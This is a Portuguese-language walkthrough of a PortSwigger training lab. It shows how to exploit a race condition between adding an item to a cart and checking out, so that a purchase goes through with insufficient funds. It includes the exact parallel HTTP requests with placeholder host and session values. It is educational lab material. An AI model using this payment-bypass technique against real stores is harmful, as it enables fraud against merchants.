# Lab 02 — Multi-Endpoint Race Conditions

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/race-conditions/lab-race-conditions-multi-endpoint  
**Categoria:** Race Conditions

## Objetivo
Comprar a jaqueta de couro explorando a janela de corrida entre a adição de item ao carrinho e a validação de pagamento no checkout.

## Vulnerabilidade
O fluxo de checkout valida o saldo no momento do processamento do pedido com base nos itens presentes no carrinho. A janela de corrida existe entre a validação de saldo (que vê apenas o cartão-presente) e a adição da jaqueta ao carrinho — se a adição ocorrer durante a validação, o pedido é aprovado com a jaqueta inclusa mas o saldo validado era apenas o do cartão-presente.

## Passos para resolver
1. Faça login com `wiener:peter`. Compre um cartão-presente para ter crédito.
2. Mapeie os endpoints:
   - `POST /cart` — adiciona item
   - `POST /cart/checkout` — finaliza pedido
   - `GET /cart` — visualiza carrinho
3. Adicione um cartão-presente ao carrinho e finalize — funciona com o saldo.
4. Tente adicionar a jaqueta e finalizar sequencialmente — fundos insuficientes.
5. **Técnica de aquecimento de conexão:** Adicione uma requisição `GET /` no início do grupo para pre-estabelecer a conexão TCP.
6. Crie o grupo de ataque com as duas requisições.
7. Certifique-se que o carrinho contém apenas cartão-presente (saldo suficiente).
8. Envie o grupo em paralelo.
9. Repita com múltiplos cartões-presente se necessário para aumentar o saldo.

## Payload / Script

**Grupo de requisições no Repeater (ordem no grupo):**

**Requisição de aquecimento:**
```
GET / HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
Cookie: session=SEU-SESSION-COOKIE
```

**Requisição A — adicionar jaqueta:**
```
POST /cart HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
Cookie: session=SEU-SESSION-COOKIE
Content-Type: application/x-www-form-urlencoded

productId=1&redir=PRODUCT&quantity=1
```

**Requisição B — finalizar checkout:**
```
POST /cart/checkout HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
Cookie: session=SEU-SESSION-COOKIE
Content-Type: application/x-www-form-urlencoded

csrf=SEU-CSRF-TOKEN
```

**Enviar em paralelo:** `Send group (parallel)` no Repeater

## Por que funciona
A race window existe no processamento do servidor entre dois endpoints distintos. O servidor valida o saldo baseado no estado do carrinho no momento em que `POST /cart/checkout` começa a processar. Se `POST /cart` (adicionando a jaqueta) chega simultaneamente, pode ocorrer um de dois cenários: (1) a jaqueta é adicionada antes da validação mas depois da leitura do carrinho para cálculo do total — aprovando o pedido com valor insuficiente; ou (2) o checkout lê o carrinho, a jaqueta é adicionada, e o carrinho é confirmado incluindo a jaqueta sem revalidar o saldo. A técnica de aquecimento de conexão TCP reduz o jitter de rede, tornando o timing mais preciso.
